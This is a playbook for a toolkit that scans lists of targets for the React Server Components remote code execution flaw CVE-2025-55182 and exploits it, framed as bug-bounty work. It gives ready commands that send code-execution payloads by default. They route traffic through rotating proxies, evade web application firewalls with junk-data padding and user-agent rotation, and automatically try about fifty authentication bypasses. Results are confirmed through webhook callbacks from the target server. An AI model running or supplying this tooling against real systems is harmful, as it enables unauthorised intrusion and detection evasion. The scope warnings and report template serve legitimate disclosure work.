# React2Shell PoC Testing Playbook v2.19

**Version:** v2.19 | **Updated:** December 8, 2025

Safe proof-of-concept commands for demonstrating CVE-2025-55182 (React Server Components RCE) to bug bounty programs.

---

## v2.19 Changes - AGGRESSIVE MODE

The scanner now includes **active RCE payload testing by default**:

- **Multiple payload variants**: Assetnote math calc, lachlan2k POCs, PowerShell
- **OS fingerprinting**: Auto-detects Windows/Linux and uses appropriate payloads
- **WAF bypass**: Junk data prepending (128KB) to evade WAF inspection
- **Stop-on-RCE**: Scanning stops immediately when RCE is confirmed
- **Callback verification**: Webhook support for definitive proof

**New Environment Variables:**
```bash
export CALLBACK_URL="https://webhook.site/YOUR-ID"  # For RCE verification
```

---

## Quick Start

**1. Set environment variables:**
```bash
export PROXY="http://username:password@p.webshare.io:80"
export CALLBACK_URL="https://webhook.site/YOUR-ID"  # Optional but recommended
```

**2. Scan targets (aggressive mode - default):**
```bash
# Full aggressive scan with RCE payload testing
python3 react_scanner_proxy.py -f targets.txt --proxy "$PROXY"

# With callback for definitive RCE proof
python3 react_scanner_proxy.py -f targets.txt --proxy "$PROXY" --callback "$CALLBACK_URL"
```

**3. Safe mode (indicator-only, no RCE execution):**
```bash
python3 react_scanner_proxy.py -f targets.txt --proxy "$PROXY" --safe-mode
```

**4. Individual target PoC testing:**
```bash
# Step 1: Validate vulnerability
python3 safe_poc_validator.py -u https://target.com -o validation_evidence.json

# Step 2: Prove code execution
python3 math_poc.py -u https://target.com -o math_evidence.json

# Step 3 (Optional): With callback for definitive proof
python3 math_poc.py -u https://target.com --callback https://webhook.site/YOUR-ID -o math_evidence.json
```

That's it! Your evidence files are ready.

---

## What to Look For

**If vulnerable:**
- `[CRITICAL] VULNERABLE` or `VULNERABILITY CONFIRMED` in output
- Flight protocol markers detected
- Calculation result in response (for math_poc.py)
- Callback received at webhook.site (if used)

**If endpoint requires auth (401/403):**
- Script automatically tests ~50 auth bypass techniques
- Look for `[✓] POTENTIAL BYPASS!` in output
- Check `math_evidence.json` → `auth_bypass_tests` → `successful_bypasses`

---

## Basic Usage Examples

### safe_poc_validator.py
```bash
# Basic
python3 safe_poc_validator.py -u https://target.com

# Save evidence
python3 safe_poc_validator.py -u https://target.com -o validation_evidence.json
```

### math_poc.py
```bash
# Basic
python3 math_poc.py -u https://target.com

# Save evidence
python3 math_poc.py -u https://target.com -o math_evidence.json

# With callback (most convincing)
python3 math_poc.py -u https://target.com --callback https://webhook.site/YOUR-ID -o math_evidence.json
```

---

## Advanced Options

### Common Options
```bash
# Use explicit proxy
python3 math_poc.py -u https://target.com --proxy "$PROXY" -o math_evidence.json

# Increase timeout for slow connections
python3 math_poc.py -u https://target.com --timeout 30 -o math_evidence.json

# Custom researcher handle (default is 'apskis')
python3 math_poc.py -u https://target.com --researcher yourhandle -o math_evidence.json

# Disable auth bypass testing
python3 math_poc.py -u https://target.com --no-auth-bypass -o math_evidence.json

# Custom endpoint
python3 math_poc.py -u https://target.com -e /api/__nextjs_action -o math_evidence.json

# Internal/corporate sites with custom CA cert
python3 math_poc.py -u https://internal.corp.com --ca-cert /path/to/ca-bundle.crt -o math_evidence.json
```

### Exit Codes for Scripting
```bash
# Exit code 0 = Vulnerable found
python3 math_poc.py -u https://target.com && echo "Vulnerable!"

# Exit code 1 = Not vulnerable or error
python3 math_poc.py -u https://target.com || echo "Not vulnerable"

# Exit code 2 = Auth bypass found (math_poc.py only)
python3 math_poc.py -u https://target.com
if [ $? -eq 2 ]; then
    echo "Auth bypass found"
fi
```

**Exit Code Reference:**
- `0` = Vulnerable (code execution confirmed)
- `1` = Not vulnerable, error, or timeout
- `2` = Auth bypass found (math_poc.py only)

---

## Command Reference

### safe_poc_validator.py
```
usage: safe_poc_validator.py [-h] -u URL [--callback CALLBACK] [--proxy PROXY]
                              [-o OUTPUT] [--timeout TIMEOUT] [--ca-cert CA_CERT]
                              [--researcher RESEARCHER]

Options:
  -u, --url URL          Target URL (required)
  --callback CALLBACK    Callback URL (webhook.site, requestbin)
  --proxy PROXY          Proxy URL (or set PROXY env var)
  -o, --output OUTPUT    Save results JSON
  --timeout TIMEOUT      Request timeout seconds (default: 15)
  --ca-cert CA_CERT      CA certificate bundle for internal sites
  --researcher RESEARCHER Bug bounty handle for headers (default: apskis)
```

### math_poc.py
```
usage: math_poc.py [-h] -u URL [-e ENDPOINT] [--proxy PROXY] [--callback CALLBACK]
                   [-o OUTPUT] [--timeout TIMEOUT] [--ca-cert CA_CERT] [--no-auth-bypass]
                   [--researcher RESEARCHER]

Options:
  -u, --url URL          Target URL (required)
  -e, --endpoint         RSC endpoint (default: /_next/rsc)
  --proxy PROXY          Proxy URL (or set PROXY env var)
  --callback CALLBACK    Callback URL to verify execution
  -o, --output OUTPUT    Save results to JSON
  --timeout TIMEOUT      Request timeout seconds (default: 15)
  --ca-cert CA_CERT      CA certificate bundle for internal sites
  --no-auth-bypass       Disable automatic auth bypass testing on 401/403
  --researcher RESEARCHER Bug bounty handle for headers (default: apskis)
```

---

## Troubleshooting

**Connection issues:**
```bash
# Increase timeout
python3 safe_poc_validator.py -u https://target.com --timeout 30
```

**SSL errors:**
- `WRONG_VERSION_NUMBER`: Target may require VPN/internal access
- `CERTIFICATE_VERIFY_FAILED`: Try `--ca-cert` option
- `TLS_ALERT_INTERNAL_ERROR`: Target may require client certificate

**WAF Blocking:**
- Scripts automatically rotate user-agents and add headers
- Try using a different proxy IP
- Wait 5-10 minutes before retrying

---

## What the Scripts Do

**Automatic features:**
- Use `$PROXY` for IP rotation (if set)
- Rotate user-agents to avoid WAF detection
- Add bug bounty headers (`X-Bug-Bounty-Handle: apskis` by default)
- Auto-run auth bypass tests on 401/403 responses (math_poc.py)
- Collect timestamps and metadata for evidence

**safe_poc_validator.py checks:**
- WAF protection (Cloudflare, AWS WAF, Google Cloud Armor, Akamai, etc.)
- RSC endpoints (`/_next/rsc`, `/api/__nextjs_action`)
- Flight protocol indicators (`$$`, `Symbol(`, `react.element`)

**math_poc.py does:**
- Generates random numbers (e.g., 5 + 3)
- Sends payload to execute calculation on server
- Checks response for calculation result (proves code execution)
- Optionally sends result to callback URL (definitive proof)
- Tests ~50 auth bypass techniques on 401/403 responses

---

## Evidence Collection

Before submitting your bug bounty report:

```
□ validation_evidence.json - Endpoint validation results
□ math_evidence.json - Code execution proof (if applicable)
□ Screenshot of webhook.site callback (if used)
□ Screenshot of vulnerable endpoint response
□ Screenshot of React version in JS bundle (from scanner results)
```

---

## Important Notes

**ONLY test if:**
- Target is in-scope for bug bounty program
- Scanner confirmed vulnerability indicators
- Program rules allow PoC development
- You're following responsible disclosure

**NEVER:**
- Execute arbitrary commands on production
- Exfiltrate real data
- Cause service disruption
- Test on out-of-scope targets

**Why it's safe:**
- Only performs arithmetic (no system commands)
- No data exfiltration
- No file system access
- Easily explainable to bug bounty programs

---

## Bug Bounty Report Template

**Title:**
```
Remote Code Execution (RCE) via CVE-2025-55182 in React Server Components
```

**If auth bypass found:**
```
Auth Bypass + Remote Code Execution Chain via CVE-2025-55182
```

**Summary:**
```
The target application uses React Server Components vulnerable to CVE-2025-55182,
allowing unauthenticated remote code execution. CVSS: 10.0 (Critical).

[If auth bypass found, add:]
Additionally, the RSC endpoint is protected by authentication, but an authentication
bypass was discovered that allows unauthenticated access. This creates a critical chain:
Auth Bypass → RCE (CVE-2025-55182).

Evidence attached:
- validation_evidence.json
- math_evidence.json (includes auth bypass test results if applicable)
- callback_screenshot.png (if applicable)
```

**Severity:**
- **CVSS:** 10.0 (Critical)
- **Priority:** P0 (Active exploitation by Chinese APT groups since Dec 3, 2025)

**Steps to Reproduce:**

1. **Prerequisites:**
   ```bash
   export PROXY="http://username:password@p.webshare.io:80"
   # Get callback URL from https://webhook.site (optional)
   ```

2. **Validate vulnerability:**
   ```bash
   python3 safe_poc_validator.py -u https://target.com -o validation_evidence.json
   ```
   **Expected:** `[CRITICAL] VULNERABILITY CONFIRMED` with Flight protocol markers

3. **Prove code execution:**
   ```bash
   python3 math_poc.py -u https://target.com --callback https://webhook.site/YOUR-ID -o math_evidence.json
   ```
   **Expected:** 
   - If endpoint is public: HTTP 200 with calculation result OR callback received
   - If endpoint requires auth (401/403): Script automatically tests ~50 auth bypass techniques
     - Check `math_evidence.json` for `auth_bypass_tests` section with successful bypasses

4. **Verify callback (if used):**
   - Check webhook.site page for incoming request from target server
   - Screenshot the callback request as evidence

**Recommended Fix:**

**If NO auth bypass found:**
```bash
npm install react@19.0.1 react-dom@19.0.1
npm install next@15.0.5  # If using Next.js
```

**If auth bypass IS found:**
```bash
# 1. Fix authentication/authorization bypass vulnerability
#    - Review and fix the bypass technique(s) identified in math_evidence.json
#    - Common fixes: Proper path normalization, header validation, method restrictions

# 2. Upgrade React (still required)
npm install react@19.0.1 react-dom@19.0.1
npm install next@15.0.5  # If using Next.js
```

---

## References

- [React Security Advisory](https://react.dev/blog/2025/12/03/critical-security-vulnerability-in-react-server-components)
- [CVE-2025-55182](https://nvd.nist.gov/vuln/detail/CVE-2025-55182)
- [AWS Threat Intelligence Report](https://aws.amazon.com/blogs/security/china-nexus-cyber-threat-groups-rapidly-exploit-react2shell-vulnerability-cve-2025-55182/)
- [SecurityWeek: Active Exploitation](https://www.securityweek.com/chinese-hackers-exploiting-react2shell-vulnerability/)

---

**Remember:** The goal is to prove the vulnerability exists safely. Math calculations, callback verification, and auth bypass testing are sufficient evidence for any bug bounty program. Never cause actual harm.
